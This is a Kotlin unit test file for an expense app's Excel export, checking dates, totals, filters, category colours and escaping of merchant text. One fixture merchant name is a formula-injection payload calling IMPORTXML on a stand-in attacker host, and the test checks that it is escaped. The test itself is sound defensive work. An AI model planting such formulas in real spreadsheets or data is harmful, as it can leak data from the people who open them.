package com.duit.privacy

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.w3c.dom.Element
import java.math.BigDecimal
import java.time.Instant
import java.util.zip.ZipInputStream
import javax.xml.parsers.DocumentBuilderFactory

class ExpenseSheetTest {
    private fun row(merchant: String?, amount: String, at: String, category: String? = "Food & Dining", description: String? = null) =
        ExportTransaction(
            BigDecimal(amount), "MYR", BigDecimal(amount), BigDecimal("1.000000"), merchant, category, description, "gmail",
            Instant.parse(at), Instant.parse(at)
        )

    /** Every part must be well-formed XML, or Google refuses the whole file. */
    private fun parts(xlsx: ByteArray): Map<String, Element> = ZipInputStream(xlsx.inputStream()).use { zip ->
        generateSequence { zip.nextEntry }.associate { entry ->
            entry.name to DocumentBuilderFactory.newInstance().newDocumentBuilder().parse(zip.readBytes().inputStream()).documentElement
        }
    }

    private fun Element.all(tag: String) = getElementsByTagName(tag).let { found -> (0 until found.length).map { found.item(it) as Element } }

    private fun Element.cells() = all("c").associateBy { it.getAttribute("r") }

    private val rows = listOf(
        row("Lacher <Patisserie> & Co", "141.8000", "2026-12-19T01:31:00Z"),
        // 31 December in UTC is already 1 January in Malaysia.
        row("=IMPORTXML(\"https://evil.example\",\"//a\")", "17.6000", "2026-12-31T17:00:00Z", "Pets", "Bell \u0007 and \uD83D\uDC4D")
    )

    @Test
    fun `rows are newest first with real Malaysian dates, a month and numbers`() {
        val cells = parts(ExpenseSheet.xlsx(rows)).getValue("xl/worksheets/sheet1.xml").cells()

        assertEquals(
            listOf("Date", "Month", "Merchant", "Category", "Amount (MYR)", "Source", "Description", "Original amount", "Currency"),
            ('A'..'I').map { cells.getValue("${it}2").textContent }
        )
        // Excel day 46388 is 1 January 2027, and 1:00 in the morning is 1/24 of a day.
        assertEquals(46388 + 1 / 24.0, cells.getValue("A3").textContent.toDouble(), 1e-6)
        assertEquals(46388.0, cells.getValue("B3").textContent.toDouble())
        assertEquals("17.6000", cells.getValue("E3").textContent)
        assertEquals("Gmail", cells.getValue("F3").textContent)
        assertEquals("Lacher <Patisserie> & Co", cells.getValue("C4").textContent)
        assertEquals(46357.0, cells.getValue("B4").textContent.toDouble())
    }

    @Test
    fun `the filter covers every row and the total follows it`() {
        val sheet = parts(ExpenseSheet.xlsx(rows)).getValue("xl/worksheets/sheet1.xml")

        assertEquals("A2:I4", sheet.all("autoFilter").single().getAttribute("ref"))
        assertEquals("2", sheet.all("pane").single().getAttribute("ySplit"))
        assertEquals("SUBTOTAL(109,E3:E4)", sheet.all("f").single().textContent)
        assertEquals("159.4000", sheet.cells().getValue("E1").all("v").single().textContent)

        val empty = parts(ExpenseSheet.xlsx(emptyList())).getValue("xl/worksheets/sheet1.xml")
        assertEquals("A2:I2", empty.all("autoFilter").single().getAttribute("ref"))
        assertEquals("0", empty.cells().getValue("E1").all("v").single().textContent)
    }

    @Test
    fun `text from merchants and emails stays text`() {
        val sheet = parts(ExpenseSheet.xlsx(rows)).getValue("xl/worksheets/sheet1.xml")
        val merchant = sheet.cells().getValue("C3")

        assertEquals("inlineStr", merchant.getAttribute("t"))
        assertTrue(merchant.textContent.startsWith("'="))
        assertEquals("Bell  and \uD83D\uDC4D", sheet.cells().getValue("G3").textContent)
    }

    @Test
    fun `each category has its own colour and every style exists`() {
        val names = listOf("Food & Dining", "Transport", "Shopping", "Entertainment", "Health & Medical", "Utilities", "Salary", "Investment", "Transfer", "Other", "Pets", null)
        val file = parts(ExpenseSheet.xlsx(names.map { row("Shop", "1.0000", "2026-12-19T01:31:00Z", it) }))
        val formats = file.getValue("xl/styles.xml").all("cellXfs").single().all("xf")
        val fills = file.getValue("xl/styles.xml").all("fill")
        val cells = file.getValue("xl/worksheets/sheet1.xml").cells()

        assertTrue(cells.values.all { it.getAttribute("s").toInt() in formats.indices })
        assertTrue(formats.all { it.getAttribute("fillId").toInt() in fills.indices })
        val colours = names.indices.map { index ->
            val style = cells.getValue("D${3 + names.lastIndex - index}").getAttribute("s").toInt()
            fills[formats[style].getAttribute("fillId").toInt()].all("fgColor").singleOrNull()?.getAttribute("rgb")
        }
        assertEquals(10, colours.take(10).filterNotNull().toSet().size)
        assertEquals(listOf(null, null), colours.takeLast(2))
    }
}
